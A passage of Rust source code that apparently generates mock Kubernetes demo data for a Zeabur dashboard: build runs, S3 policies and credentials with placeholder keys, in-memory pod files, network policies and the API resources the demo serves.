            "imageID": "", "state": {"terminated": {"exitCode": 0, "reason": "Completed",
                "startedAt": format!("2026-10-23T08:00:{from}Z"),
                "finishedAt": format!("2026-10-23T08:00:{to}Z")}}})
    };
    blog.pods.push(from(json!({
        "metadata": {"name": name, "namespace": "blog",
            "creationTimestamp": "2026-10-23T08:00:00Z",
            "labels": {"builder.zeabur.com/buildrun": "docs-x7k2p"},
            "ownerReferences": [{"apiVersion": "batch/v1", "kind": "Job", "name": "docs-x7k2p",
                "uid": "docs-x7k2p", "controller": true}]},
        "spec": {"nodeName": "vps-3",
            "initContainers": [{"name": "fetch", "image": "example"}, {"name": "plan", "image": "example"}],
            "containers": [{"name": "build", "image": "example"}]},
        "status": {"phase": if failed { "Failed" } else { "Running" },
            "initContainerStatuses": [init("fetch", "22", "24"), init("plan", "24", "30")],
            "containerStatuses": [{"name": "build", "ready": !failed, "restartCount": 0,
                "image": "example", "imageID": "", "state": state}]}
    })));
    let fetch = "Fetching 3f9a1c2b7d4e5f60718293a4b5c6d7e8f9012345 from https://github.com/example/docs.git";
    let plan = [
        "",
        "  Railpack 0.15.1",
        "  ",
        "  ↳ Detected Node",
        "  ↳ Using npm package manager",
        "  ",
        "  Packages",
        "  ──────────",
        "  node  │  24.9.0  │  package.json > engines > node (>=24)",
        "  ",
        "  Steps",
        "  ──────────",
        "  ▸ install",
        "    $ npm ci",
        "  ",
        "  ▸ build",
        "    $ npm run build",
        "  ",
        "  Deploy",
        "  ──────────",
        "    $ npm run start",
    ]
    .join("\n");
    s.logs
        .insert(format!("blog/{name}/fetch"), fetch.to_owned());
    s.logs.insert(format!("blog/{name}/plan"), plan);
    s.logs
        .insert(format!("blog/{name}/build"), docs_build_log(failed));
}

/// A key of the object storage `files` that can only read `uploads`.
fn cdn_key() -> Vec<DynamicObject> {
    let store = json!({"name": "files"});
    let meta = json!({"name": "files-cdn", "namespace": "lab", "resourceVersion": "1",
        "generation": 1});
    [
        json!({"kind": "S3Identity", "spec": {"seaweedRef": store},
            "status": {"observedGeneration": 1, "phase": "Ready", "identityName": "files-cdn"}}),
        json!({"kind": "S3Policy", "spec": {"seaweedRef": store, "statements": [
            {"effect": "Allow", "actions": ["s3:ListBucket", "s3:GetBucketLocation"],
                "resources": ["uploads"]},
            {"effect": "Allow", "actions": ["s3:GetObject"], "resources": ["uploads/*"]}]},
            "status": {"observedGeneration": 1, "phase": "Ready", "policyName": "files-cdn"}}),
        json!({"kind": "S3PolicyBinding", "spec": {"seaweedRef": store,
            "policyRef": {"name": "files-cdn"},
            "subjects": [{"kind": "S3Identity", "name": "files-cdn"}]},
            "status": {"observedGeneration": 1, "phase": "Ready", "policyName": "files-cdn",
                "attachedSubjects": ["files-cdn"]}}),
        json!({"kind": "S3Credentials", "spec": {"seaweedRef": store,
                "identityRef": {"name": "files-cdn"}},
            "status": {"phase": "Ready", "accessKey": "ZK7P3D9V5HTC",
                "identityName": "files-cdn", "secretName": "files-cdn"}}),
    ]
    .into_iter()
    .map(|mut object| {
        if let Some(fields) = object.as_object_mut() {
            fields.insert("apiVersion".into(), json!("seaweed.seaweedfs.com/v1"));
            fields.insert("metadata".into(), meta.clone());
        }
        from(object)
    })
    .collect()
}

/// Two keys of `files` made by hand: `partner`, whose policy has an IAM name of its own, and
/// `archive`, which `SeaweedFS` keeps when its object goes.
fn outside_keys() -> Vec<DynamicObject> {
    let object = |kind: &str, name: &str, mut spec: Value, status: Value| {
        if let Some(fields) = spec.as_object_mut() {
            fields.insert("seaweedRef".into(), json!({"name": "files"}));
        }
        from(
            json!({"apiVersion": "seaweed.seaweedfs.com/v1", "kind": kind,
            "metadata": {"name": name, "namespace": "lab", "resourceVersion": "1"}, "spec": spec, "status": status}),
        )
    };
    let document = json!({"Version": "2012-10-17", "Statement": [
        {"Effect": "Allow", "Action": "s3:*", "Resource": "arn:aws:s3:::uploads/archive/*"}]});
    vec![
        object(
            "S3Identity",
            "partner",
            json!({"name": "partner-app"}),
            json!({}),
        ),
        object(
            "S3Policy",
            "uploads-readers",
            json!({"name": "reader", "statements": [
                {"effect": "Allow", "actions": ["s3:ListBucket", "s3:GetBucketLocation"],
                    "resources": ["uploads"]},
                {"effect": "Allow", "actions": ["s3:GetObject"], "resources": ["uploads/*"]}]}),
            json!({"policyName": "reader"}),
        ),
        object(
            "S3PolicyBinding",
            "partner-reads",
            json!({"policyRef": {"name": "reader"}, "subjects": [{"name": "partner"}]}),
            json!({"policyName": "reader", "attachedSubjects": ["partner-app"]}),
        ),
        object(
            "S3Credentials",
            "partner",
            json!({"identityRef": {"name": "partner"}}),
            json!({"phase": "Ready", "accessKey": "4QH8XW2MJR6T", "identityName": "partner-app"}),
        ),
        object(
            "S3Policy",
            "archive",
            json!({"policyDocument": document.to_string()}),
            json!({}),
        ),
        object(
            "S3PolicyBinding",
            "archive",
            json!({"policyRef": {"name": "archive"}, "subjects": [{"name": "archive"}]}),
            json!({"policyName": "archive", "attachedSubjects": ["archive"]}),
        ),
        object(
            "S3Credentials",
            "archive",
            json!({"identityRef": {"name": "archive"}, "reclaimPolicy": "Retain"}),
            json!({"phase": "Ready", "accessKey": "9NC5TB7KQV3Z", "identityName": "archive"}),
        ),
    ]
}

use zeabur_api::cluster::ai_builder::LABEL as AI_LABEL;

const AI_SECRET: &str = "zeabur-ai-builder-7e20c18a8d41e6126ef324d9315f3754";

fn has_ai() -> bool {
    std::env::var("ZEABUR_DEMO_AI").as_deref() != Ok("none")
}

/// The AI builder, set up for blog.
fn agent_builder() -> DynamicObject {
    serde_json::from_value(json!({
        "apiVersion": "builder.zeabur.com/v1alpha1", "kind": "ClusterBuilder",
        "metadata": {"name": "agent", "resourceVersion": "1"},
        "spec": {"type": "agent", "agent": {
            "model": {"provider": "anthropic", "model": "claude-sonnet-5-6",
            "auth": {"type": "apiKey", "apiKey": {"name": AI_SECRET, "key": "api-key"}}}},
            "frontend": {"type": "dockerfile.v0"}}
    }))
    .expect("a ClusterBuilder")
}

/// Two directories of the same branch publish the same image.
fn geoip_builds() -> impl Iterator<Item = DynamicObject> {
    ["city","country"].into_iter().flat_map(|dir| {
        let name = format!("geoip-{dir}");
        let at = if dir == "city" { "2026-10-26T07:30:00Z" } else { "2026-10-26T08:34:00Z" };
        [
            from(json!({
                "apiVersion":"builder.zeabur.com/v1alpha1","kind":"Build",
                "metadata":{"name":name,"namespace":"analytics","resourceVersion":"3"},
                "spec":{"builderRef":"dockerfile","source":{"type":"git","contextDir":format!("services/{dir}"),
                    "git":{"url":"https://github.com/example/geoip.git","ref":"main"}},
                    "output":{"image":"ghcr.io/example/analytics-geoip"}},
                "status":{"lastSuccessfulRun":{"name":format!("{name}-1"),
                    "image": format!("ghcr.io/example/analytics-geoip:{dir}")}}
            })),
            from(json!({
                "apiVersion":"builder.zeabur.com/v1alpha1","kind":"BuildRun",
                "metadata":{"name":format!("{name}-1"),"namespace":"analytics","creationTimestamp":at},
                "spec":{"buildRef":name,"revision":"1ce75d01b6978863647da42557a707a479da3a51"},
                "status":{"phase":"Succeeded","completionTime":at}
            }))
        ]
    })
}

/// Lab's storefront, built from its Dockerfile, whose image declares a port the service has no
/// address for yet.
fn storefront_build() -> DynamicObject {
    serde_json::from_value(json!({
        "apiVersion": "builder.zeabur.com/v1alpha1", "kind": "Build",
        "metadata": {"name": "storefront", "namespace": "lab"},
        "spec": {"builderRef": "dockerfile",
            "source": {"type": "git", "git": {"url": "https://github.com/example/storefront.git", "ref": "main"}},
            "output": {"image": "zot.zot.svc:5000/lab/storefront"}},
        "status": {"lastSuccessfulRun": {"name": "storefront-12",
                "image": "zot.zot.svc:5000/lab/storefront:main-12-c81e4a0",
                "exposedPorts": ["3000/tcp"]},
            "conditions": [{"type": "SourceReady", "status": "True", "reason": "Resolved",
                    "lastTransitionTime": "2026-10-23T08:00:00Z"},
                {"type": "Ready", "status": "True", "reason": "Succeeded",
                    "lastTransitionTime": "2026-10-23T08:00:00Z"}]}
    }))
    .expect("a Build")
}

/// `ZEABUR_DEMO_WRONG_PORT`: `1` adds lab's checkout, built from a Dockerfile that declares 3000
/// while the service uses 8080, whose readiness check keeps being refused; `no-expose` makes its
/// image declare no port.
fn wrong_port() -> Option<String> {
    std::env::var("ZEABUR_DEMO_WRONG_PORT").ok()
}

/// `ZEABUR_DEMO_WARN=Deployment/web=<text>;Namespace/shop=<text>`: the `Warning` kube-apiserver
/// sends with each write of that object, dry runs included.
fn write_warnings() -> BTreeMap<String, Vec<String>> {
    let mut warnings = BTreeMap::<String, Vec<String>>::new();
    for (object, text) in std::env::var("ZEABUR_DEMO_WARN")
        .unwrap_or_default()
        .split(';')
        .filter_map(|pair| pair.split_once('='))
    {
        warnings
            .entry(object.to_owned())
            .or_default()
            .push(text.to_owned());
    }
    warnings
}

/// Lab's MongoDB made with MongoDB Controllers for Kubernetes, which Zeabur does not create.
fn mongodb_community() -> DynamicObject {
    from(json!({
        "apiVersion": "mongodbcommunity.mongodb.com/v1", "kind": "MongoDBCommunity",
        "metadata": {"name": "events", "namespace": "lab", "creationTimestamp": created("events")},
        "spec": {"members": 3, "type": "ReplicaSet", "version": "8.0.12",
            "users": [{"name": "app", "db": "admin",
                "passwordSecretRef": {"name": "events-app-password"},
                "roles": [{"name": "readWrite", "db": "events"}],
                "scramCredentialsSecretName": "events-app"}]},
        "status": {"phase": "Running", "version": "8.0.12", "currentMongoDBMembers": 3}
    }))
}

fn checkout_build() -> Vec<DynamicObject> {
    let Some(variant) = wrong_port() else {
        return Vec::new();
    };
    let ports = if variant == "no-expose" {
        json!([])
    } else {
        json!(["3000/tcp"])
    };
    vec![
        serde_json::from_value(json!({
            "apiVersion": "builder.zeabur.com/v1alpha1", "kind": "Build",
            "metadata": {"name": "checkout", "namespace": "lab"},
            "spec": {"builderRef": "dockerfile",
                "source": {"type": "git", "git": {"url": "https://github.com/example/checkout.git", "ref": "main"}},
                "output": {"image": "zot.zot.svc:5000/lab/checkout"}},
            "status": {"lastSuccessfulRun": {"name": "checkout-1",
                    "image": "zot.zot.svc:5000/lab/checkout:main-1-5d41402",
                    "exposedPorts": ports},
                "conditions": [{"type": "SourceReady", "status": "True", "reason": "Resolved",
                        "lastTransitionTime": "2026-10-23T08:00:00Z"},
                    {"type": "Ready", "status": "True", "reason": "Succeeded",
                        "lastTransitionTime": "2026-10-23T08:00:00Z"}]}
        }))
        .expect("a Build"),
    ]
}

/// One namespace's hand-written objects in `demo-data/<namespace>.yaml`: a manifest each, split
/// by `---`. A string `now`, `now-2d4h` or `now+30m` (units `d`, `h`, `m`, `s`) is a time
/// relative to the demo clock. A Secret lists its keys under `data` with empty values; only the
/// count is read.
const DEMO_DATA: [(&str, &str); 12] = [
    ("analytics", include_str!("demo-data/analytics.yaml")),
    ("billing", include_str!("demo-data/billing.yaml")),
    ("blog", include_str!("demo-data/blog.yaml")),
    ("cert-manager", include_str!("demo-data/cert-manager.yaml")),
    ("edge", include_str!("demo-data/edge.yaml")),
    (
        "internal-tools",
        include_str!("demo-data/internal-tools.yaml"),
    ),
    ("intranet", include_str!("demo-data/intranet.yaml")),
    ("kube-system", include_str!("demo-data/kube-system.yaml")),
    ("lab", include_str!("demo-data/lab.yaml")),
    ("payments", include_str!("demo-data/payments.yaml")),
    ("shop", include_str!("demo-data/shop.yaml")),
    ("", include_str!("demo-data/cluster.yaml")),
];

/// The demo's own objects, then the scenes `ZEABUR_DEMO_SCENES` names (`crashloop,…`), each in
/// the namespace of its name.
fn demo_data() -> Scene {
    let mut files: Vec<(&str, String)> = DEMO_DATA
        .iter()
        .map(|(namespace, source)| (*namespace, (*source).to_owned()))
        .collect();
    if wrong_port().is_some() {
        for (namespace, source) in &mut files {
            if *namespace == "lab" {
                source.push_str("\n---\n");
                source.push_str(include_str!("demo-data/lab-wrong-port.yaml"));
            }
        }
    }
    let files: Vec<(&str, &str)> = files
        .iter()
        .map(|(namespace, source)| (*namespace, source.as_str()))
        .collect();
    let mut data = Scene::parse(&files, clock()).expect("valid demo-data");
    for name in scenes() {
        let scene = Scene::load(&name, clock()).expect("a scene in fixtures/scenes");
        data.objects.extend(scene.objects);
        data.events.extend(scene.events);
        data.replica_sets.extend(scene.replica_sets);
    }
    data
}

/// The custom kinds whose schemas the YAML editor can check, as their components define them.
fn definitions() -> Vec<CustomResourceDefinition> {
    [
        include_str!("../../../fixtures/crds/cloudnative-pg.yaml"),
        include_str!("../../../fixtures/crds/k8up.yaml"),
        include_str!("../../../fixtures/crds/keda.yaml"),
        include_str!("../../../fixtures/crds/mariadb-operator.yaml"),
    ]
    .into_iter()
    .flat_map(|crds| {
        serde_saphyr::from_multiple::<CustomResourceDefinition>(crds).expect("valid definitions")
    })
    .collect()
}

/// The scenes `ZEABUR_DEMO_SCENES` names, comma-separated.
fn scenes() -> Vec<String> {
    std::env::var("ZEABUR_DEMO_SCENES")
        .unwrap_or_default()
        .split(',')
        .filter(|name| !name.is_empty())
        .map(str::to_owned)
        .collect()
}

/// A Deployment of a component, with its one replica ready.
fn component_workload(namespace: &str, name: &str, labels: &Value) -> DynamicObject {
    from(json!({
        "apiVersion": "apps/v1", "kind": "Deployment",
        "metadata": {"name": name, "namespace": namespace, "labels": labels},
        "spec": {"replicas": 1},
        "status": {"replicas": 1, "readyReplicas": 1, "availableReplicas": 1}
    }))
}

fn demo_components() -> Vec<DynamicObject> {
    let mut components: Vec<DynamicObject> = vec![
        from(
            json!({"apiVersion":"networking.k8s.io/v1","kind":"IngressClass","metadata":{"name":"traefik"},"spec":{"controller":"traefik.io/ingress-controller"}}),
        ),
        from(
            json!({"apiVersion":"helm.cattle.io/v1","kind":"HelmChart","metadata":{"name":"traefik","namespace":"kube-system"},"spec":{"chart":"https://%{KUBERNETES_API}%/static/charts/traefik-41.6.101+up41.6.1.tgz"}}),
        ),
        from(
            json!({"apiVersion":"apiregistration.k8s.io/v1","kind":"APIService","metadata":{"name":"v1beta1.metrics.k8s.io"}}),
        ),
        from(
            json!({"apiVersion":"apiextensions.k8s.io/v1","kind":"CustomResourceDefinition","metadata":{"name":"certificates.cert-manager.io"}}),
        ),
        component_workload(
            "kube-system",
            "traefik",
            &json!({"app.kubernetes.io/name": "traefik", "helm.sh/chart": "traefik-41.6.101_up41.6.1"}),
        ),
        component_workload(
            "kube-system",
            "metrics-server",
            &json!({"k8s-app": "metrics-server"}),
        ),
        component_workload(
            "cert-manager",
            "cert-manager",
            &json!({"app.kubernetes.io/name": "cert-manager", "helm.sh/chart": "cert-manager-v1.19.1"}),
        ),
    ];
    if std::env::var_os("ZEABUR_DEMO_KEEL").is_some() {
        components.push(component_workload(
            "keel",
            "keel",
            &json!({"app": "keel", "helm.sh/chart": "keel-1.0.5"}),
        ));
    }
    components
}

/// A client certificate and its key, as text that says it is neither.
fn demo_certificate() -> BTreeMap<String, Vec<u8>> {
    ["client.crt", "client.key"]
        .map(|name| {
            let text =
                format!("-----BEGIN DEMO-----\nThe demo has no real {name}.\n-----END DEMO-----\n");
            (name.to_owned(), text.into_bytes())
        })
        .into()
}

/// What the pods of `shop` hold: a Node.js program in `/app` with its mounted files, and a
/// database's disk.
fn pod_files() -> BTreeMap<String, MemoryFiles> {
    let system = || {
        let mut files = MemoryFiles::default();
        for folder in ["bin", "dev", "home", "lib", "proc", "sys", "usr", "var"] {
            files.directory(&format!("/{folder}"));
        }
        files
            .directory("/tmp")
            .file("/etc/hosts", "127.0.0.1  localhost\n::1        localhost\n")
            .file("/etc/resolv.conf", "nameserver 10.43.0.10\n");
        files
    };
    let mut app = system();
    app.working_dir = Some("/app".to_owned());
    app.directory("/app/node_modules")
        .directory("/app/src")
        .file("/app/public/index.html", "<!doctype html>\n<title>Shop</title>\n<div id=\"root\"></div>\n")
        .file("/app/public/favicon.ico", vec![0_u8; 15_406])
        .file(
            "/app/package.json",
            "{\n  \"name\": \"web\",\n  \"version\": \"1.4.2\",\n  \"scripts\": {\n    \"start\": \"node server.js\"\n  }\n}\n",
        )
        .file(
            "/app/server.js",
            "import { createServer } from \"node:http\"\n\nconst port = process.env.PORT ?? 3000\n\ncreateServer(handler).listen(port, () => {\n  console.log(`listening on ${port}`)\n})\n",
        )
        .file(
            "/app/config/app.yaml",
            "theme: light\nitemsPerPage: 24\ncheckout:\n  guest: true\n",
        )
        .file("/app/src/handler.js", "export function handler(req, res) {\n  res.end(\"ok\")\n}\n")
        .file("/app/public/logo.png", PIXEL)
        .file("/data/uploads/ana.png", PIXEL)
        .file("/data/uploads/ben.png", PIXEL)
        .file("/data/import.csv", "sku,price\nA-100,42.50\nA-101,18.00\n")
        .file("/data/video.mp4", vec![0_u8; 24_000_000])
        .file("/app/flags.json", "{\n  \"newCheckout\": true\n}\n")
        .file("/app/certs/client.crt", "hidden")
        .file("/app/certs/client.key", "hidden");
    let mut database = system();
    database
        .file("/data/PG_VERSION", "18\n")
        .file(
            "/data/postgresql.conf",
            "listen_addresses = '*'\nmax_connections = 100\nshared_buffers = 128MB\n",
        )
        .directory("/data/base")
        .file(
            "/data/pg_wal/000000010000000000000004",
            vec![0_u8; 2_000_000],
        );
    let mut redis = system();
    redis.file("/data/dump.rdb", vec![0_u8; 48_000]);
    let mut mongo = system();
    mongo
        .file("/data/db/WiredTiger", "WiredTiger\nWiredTiger 12.0.0\n")
        .file("/data/db/storage.bson", vec![0_u8; 114])
        .file("/data/db/collection-0.wt", vec![0_u8; 36_000_000])
        .file("/data/db/index-1.wt", vec![0_u8; 4_300_000])
        .file(
            "/data/db/journal/WiredTigerLog.0000000001",
            vec![0_u8; 1_000_000],
        );
    let mut pods: BTreeMap<String, MemoryFiles> = BTreeMap::from([
        ("shop/db-0".to_owned(), database),
        ("shop/redis-0".to_owned(), redis),
    ]);
    for pod in ["web-7c9d8-abcde", "web-7c9d8-fghij", "worker-84c2d-h7j6k"] {
        pods.insert(format!("shop/{pod}"), app.clone());
    }
    for member in 0..3 {
        pods.insert(format!("shop/sessions-rs0-{member}"), mongo.clone());
    }
    pods
}

fn state() -> State {
    let namespace = |name: &str, adopted: bool| -> Namespace {
        let labels = if adopted {
            json!({"zeabur.com/project": "true"})
        } else {
            json!({})
        };
        let uid = format!("uid-of-{name}");
        from(json!({"metadata": {"name": name, "uid": uid, "labels": labels}}))
    };
    let platform = |name: &str| -> Namespace {
        from(json!({"metadata": {"name": name, "labels": {"zeabur.com/platform": "true"}}}))
    };
    let data = demo_data();
    let mut objects = BTreeMap::new();
    for mut project in data.objects {
        place(&mut project.pods);
        for meta in project
            .config_maps
            .iter_mut()
            .map(|c| &mut c.metadata)
            .chain(project.secrets.iter_mut().map(|s| &mut s.secret.metadata))
        {
            meta.resource_version.get_or_insert_with(|| "1".to_owned());
        }
        objects.insert(project.namespace.clone(), project);
    }
    nightly_runs(&mut objects);
    if let Some(shop) = objects.get_mut("shop") {
        shop.jobs.push(from(json!({
            "metadata":{"namespace":"shop","name":"restore-data-redis-0-restore-1","uid":"job-restore",
                "ownerReferences":[{"apiVersion":"k8up.io/v1","kind":"Restore","name":"data-redis-0-restore-1","uid":"redis-restore","controller":true}]},
            "status":{"conditions":[{"type":"Complete","status":"True"}],"completionTime":minutes_ago(88)}
        })));
        shop.pods.push(from(json!({
            "metadata":{"namespace":"shop","name":"restore-data-redis-0-restore-1-q4knw","uid":"pod-restore",
                "labels":{"batch.kubernetes.io/job-name":"restore-data-redis-0-restore-1"},
                "ownerReferences":[{"apiVersion":"batch/v1","kind":"Job","name":"restore-data-redis-0-restore-1","uid":"job-restore","controller":true}]},
            "spec":{"containers":[{"name":"restore","image":"k8up","command":["restore"]}]},
            "status":{"phase":"Succeeded"}
        })));
    }
    let pods = demo_pods(&objects);
    let live = pod_metrics(&pods);
    PODS.get_or_init(|| pods);
    let answer: zeabur_kube::memory::ProxyAnswer = store;
    let log_store: ProxyTextAnswer = log_store;
    let log = (1..=40)
        .map(|i| {
            format!(
                "2026-10-14T08:{i:02}:00Z \u{1b}[32mINFO\u{1b}[0m GET /products 200 {}ms",
                i % 7 + 3
            )
        })
        .collect::<Vec<_>>()
        .join("\n");
    State {
        identity: Identity {
            username: "zeabur:alice".to_owned(),
            groups: vec!["zeabur:admins".to_owned()],
            ..Identity::default()
        },
        namespaces: [
            namespace("shop", true),
            namespace("blog", true),
            namespace("lab", true),
            namespace("billing", true),
            namespace("payments", true),
            namespace("analytics", true),
            namespace("internal-tools", true),
            namespace("edge", true),
            namespace("default", false),
            namespace("intranet", false),
            namespace("kube-system", false),
            platform("observability"),
            namespace("zeabur-api-tokens", false),
        ]
        .into_iter()
        .chain(scenes().iter().map(|name| namespace(name, true)))
        .map(|mut project| {
            // Older than any history the demo shows.
            project.metadata.creation_timestamp = Some(from(json!(minutes_ago(90 * 24 * 60))));
            project
        })
        .collect(),
        objects,
        definitions: definitions(),
        printer_columns: printer_columns(),
        events: data.events,
        nodes: data.nodes,
        replica_sets: data.replica_sets,
        // metrics-server and system-upgrade-controller, read through their modules; and
        // NetworkPolicy, so a ready-made policy shows among the objects and can be deleted; k3s's
        // HelmChart, which the components page reads, and HelmChartConfig, which holds a
        // component's values.
        served: vec![
            ServedResource::readable("helm.cattle.io", "v1", "helmcharts", "HelmChart", true),
            ServedResource {
                verbs: ["create", "delete", "get", "list", "patch"]
                    .map(str::to_owned)
                    .to_vec(),
                ..ServedResource::readable(
                    "helm.cattle.io",
                    "v1",
                    "helmchartconfigs",
                    "HelmChartConfig",
                    true,
                )
            },
            ServedResource::readable(
                "apiextensions.k8s.io",
                "v1",
                "customresourcedefinitions",
                "CustomResourceDefinition",
                false,
            ),
            ServedResource::readable("metrics.k8s.io", "v1beta1", "nodes", "NodeMetrics", false),
            ServedResource::readable("metrics.k8s.io", "v1beta1", "pods", "PodMetrics", true),
            ServedResource::readable(
                "networking.k8s.io",
                "v1",
                "networkpolicies",
                "NetworkPolicy",
                true,
            ),
            ServedResource::readable("upgrade.cattle.io", "v1", "plans", "Plan", true),
            ServedResource::readable("longhorn.io", "v1beta2", "volumes", "Volume", true),
            ServedResource::readable("longhorn.io", "v1beta2", "replicas", "Replica", true),
            ServedResource {
                verbs: ["create", "delete", "get", "list"].map(str::to_owned).to_vec(),
                ..ServedResource::readable(
                    "operator.victoriametrics.com",
                    "v1beta1",
                    "vmprobes",
                    "VMProbe",
                    true,
                )
            },
            ServedResource {
                verbs: ["create", "delete", "get", "list"].map(str::to_owned).to_vec(),
                ..ServedResource::readable(
                    "autoscaling.k8s.io",
                    "v1",
                    "verticalpodautoscalers",
                    "VerticalPodAutoscaler",
                    true,
                )
            },
            ServedResource {
                verbs: ["create", "delete", "get", "list", "patch"]
                    .map(str::to_owned)
                    .to_vec(),
                ..ServedResource::readable("traefik.io", "v1alpha1", "middlewares", "Middleware", true)
            },
            ServedResource::readable("cert-manager.io", "v1", "certificates", "Certificate", true),
            ServedResource::readable(
                "acme.cert-manager.io",
                "v1",
                "challenges",
                "Challenge",
                true,
            ),
            ServedResource::readable("postgresql.cnpg.io", "v1", "clusters", "Cluster", true),
            ServedResource::readable(
                "external-secrets.io",
                "v1",
                "externalsecrets",
                "ExternalSecret",
                true,
            ),
            ServedResource::readable(
                "external-secrets.io",
                "v1",
                "secretstores",
                "SecretStore",
                true,
            ),
            ServedResource::readable(
                "moco.cybozu.com",
                "v1beta2",
                "mysqlclusters",
                "MySQLCluster",
                true,
            ),
            ServedResource::readable(
                "moco.cybozu.com",
                "v1beta2",
                "backuppolicies",
                "BackupPolicy",
                true,
            ),
            ServedResource::readable("k8s.mariadb.com", "v1alpha1", "mariadbs", "MariaDB", true),
            ServedResource::readable("k8s.mariadb.com", "v1alpha1", "backups", "Backup", true),
            ServedResource::readable(
                "dragonflydb.io",
                "v1alpha1",
                "dragonflies",
                "Dragonfly",
                true,
            ),
            ServedResource::readable(
                "seaweed.seaweedfs.com",
                "v1",
                "seaweeds",
                "Seaweed",
                true,
            ),
            ServedResource::readable(
                "seaweed.seaweedfs.com",
                "v1",
                "buckets",
                "Bucket",
                true,
            ),
            ServedResource::readable(
                "seaweed.seaweedfs.com",
                "v1",
                "s3identities",
                "S3Identity",
                true,
            ),
            ServedResource::readable(
                "seaweed.seaweedfs.com",
                "v1",
                "s3credentials",
                "S3Credentials",
                true,
            ),
            ServedResource::readable(
                "seaweed.seaweedfs.com",
                "v1",
                "s3policies",
                "S3Policy",
                true,
            ),
            ServedResource::readable(
                "seaweed.seaweedfs.com",
                "v1",
                "s3policybindings",
                "S3PolicyBinding",
                true,
            ),
            ServedResource::readable("batch", "v1", "jobs", "Job", true),
            ServedResource::readable("", "v1", "serviceaccounts", "ServiceAccount", true),
            ServedResource::readable(
                "postgresql.cnpg.io",
                "v1",
                "scheduledbackups",
                "ScheduledBackup",
                true,
            ),
            ServedResource::readable("postgresql.cnpg.io", "v1", "backups", "Backup", true),
            ServedResource::readable(
                "barmancloud.cnpg.io",
                "v1",
                "objectstores",
                "ObjectStore",
                true,
            ),
            ServedResource::readable(
                "mongodbcommunity.mongodb.com",
                "v1",
                "mongodbcommunity",
                "MongoDBCommunity",
                true,
            ),
            ServedResource::readable(
                "psmdb.percona.com",
                "v1",
                "perconaservermongodbs",
                "PerconaServerMongoDB",
                true,
            ),
            ServedResource::readable(
                "psmdb.percona.com",
                "v1",
                "perconaservermongodbbackups",
                "PerconaServerMongoDBBackup",
                true,
            ),
            ServedResource::readable(
                "psmdb.percona.com",
                "v1",
                "perconaservermongodbrestores",
                "PerconaServerMongoDBRestore",
                true,
            ),
            ServedResource::readable("builder.zeabur.com", "v1alpha1", "builds", "Build", true),
            ServedResource::readable(
                "builder.zeabur.com",
                "v1alpha1",
                "buildruns",
                "BuildRun",
                true,
            ),
            ServedResource::readable(
                "builder.zeabur.com",
                "v1alpha1",
                "clusterbuilders",
                "ClusterBuilder",
                false,
            ),
            ServedResource::readable("identity.zeabur.com", "v1alpha1", "users", "User", true),
            ServedResource::readable(
                "identity.zeabur.com",
                "v1alpha1",
                "credentials",
                "Credential",
                true,
            ),
            ServedResource::readable(
                "identity.zeabur.com",
                "v1alpha1",
                "invitations",
                "Invitation",
                true,
            ),
            ServedResource::readable("identity.zeabur.com", "v1alpha1", "grants", "Grant", true),
            ServedResource::readable(
                "identity.zeabur.com",
                "v1alpha1",
                "oauthclients",
                "OAuthClient",
                true,
            ),
            ServedResource::readable(
                "rbac.authorization.k8s.io",
                "v1",
                "rolebindings",
                "RoleBinding",
                true,
            ),
            ServedResource::readable(
                "rbac.authorization.k8s.io",
                "v1",
                "clusterrolebindings",
                "ClusterRoleBinding",
                false,
            ),
            ServedResource::readable(
                "gateway.networking.k8s.io",
                "v1",
                "gateways",
                "Gateway",
                true,
            ),
            ServedResource::readable("", "v1", "serviceaccounts", "ServiceAccount", true),
        ]
        .into_iter()
        .chain([ServedResource::readable("apiregistration.k8s.io","v1","apiservices","APIService",false)])
        .chain(velero_served())
        .chain(k8up_served())
        .chain(alerting_served())
        .chain([ServedResource {
            verbs: ["create", "delete", "get", "list", "patch"]
                .map(str::to_owned)
                .to_vec(),
            ..ServedResource::readable(
                "keda.sh",
                "v1alpha1",
                "scaledobjects",
                "ScaledObject",
                true,
            )
        }])
        .chain([ServedResource::readable(
            "autoscaling",
            "v2",
            "horizontalpodautoscalers",
            "HorizontalPodAutoscaler",
            true,
        )])
        .chain([ServedResource {
            verbs: ["create", "get", "list", "patch"].map(str::to_owned).to_vec(),
            ..ServedResource::readable(
                "cert-manager.io",
                "v1",
                "clusterissuers",
                "ClusterIssuer",
                false,
            )
        }])
        .filter(|r| identity_installed() || r.group != "identity.zeabur.com")
        .collect(),
        dynamic: vec![
            // The Gateway of the shop's HTTPRoute, which accepts routes from every namespace.
            from(json!({
                "apiVersion": "gateway.networking.k8s.io/v1", "kind": "Gateway",
                "metadata": {"name": "public", "namespace": "gateway", "resourceVersion": "1"},
                "spec": {"gatewayClassName": "traefik", "listeners": [
                    {"name": "web", "port": 8000, "protocol": "HTTP",
                     "allowedRoutes": {"namespaces": {"from": "All"}}},
                    {"name": "websecure", "port": 8443, "protocol": "HTTPS",
                     "hostname": "*.shop.example.com",
                     "allowedRoutes": {"namespaces": {"from": "All"}}}
                ]}
            })),
            // billing is isolated, and lets payments in.
            from_typed(zeabur_core::isolation::project_policy("billing")),
            from(json!({
                "apiVersion": "networking.k8s.io/v1", "kind": "NetworkPolicy",
                "metadata": {"name": "zeabur-allow-from-payments", "namespace": "billing"},
                "spec": {"podSelector": {}, "policyTypes": ["Ingress"], "ingress": [{"from": [
                    {"namespaceSelector": {"matchLabels": {"kubernetes.io/metadata.name": "payments"}}}]}]}
            })),
            from(json!({
                "apiVersion": "traefik.io/v1alpha1", "kind": "Middleware",
                "metadata": {"name": "web-error-pages", "namespace": "shop",
                    "resourceVersion": "4",
                    "ownerReferences": [{"apiVersion": "networking.k8s.io/v1", "kind": "Ingress",
                        "name": "web", "uid": "0e9b1c44-6a43-4c55-9d0b-7f3f2a1d0001"}]},
                "spec": {"errors": {"status": ["502-504"],
                    "service": {"name": "error-pages", "port": 8080}, "query": "/{status}.html"}}
            })),
            from(json!({
                "apiVersion": "traefik.io/v1alpha1", "kind": "Middleware",
                "metadata": {"name": "web-redirect-www-shop-example-com", "namespace": "shop",
                    "resourceVersion": "3",
                    "ownerReferences": [{"apiVersion": "networking.k8s.io/v1", "kind": "Ingress",
                        "name": "web", "uid": "0e9b1c44-6a43-4c55-9d0b-7f3f2a1d0001"}]},
                "spec": {"redirectRegex": {
                    "regex": "^https?://www\\.shop\\.example\\.com(:[0-9]+)?/(.*)",
                    "replacement": "https://shop.example.com/${2}", "permanent": true}}
            })),
            certificate(
                "shop",
                "shop-tls",
                "shop.example.com",
                &json!([{"type": "Ready", "status": "True", "reason": "Ready"}]),
            ),
            certificate(
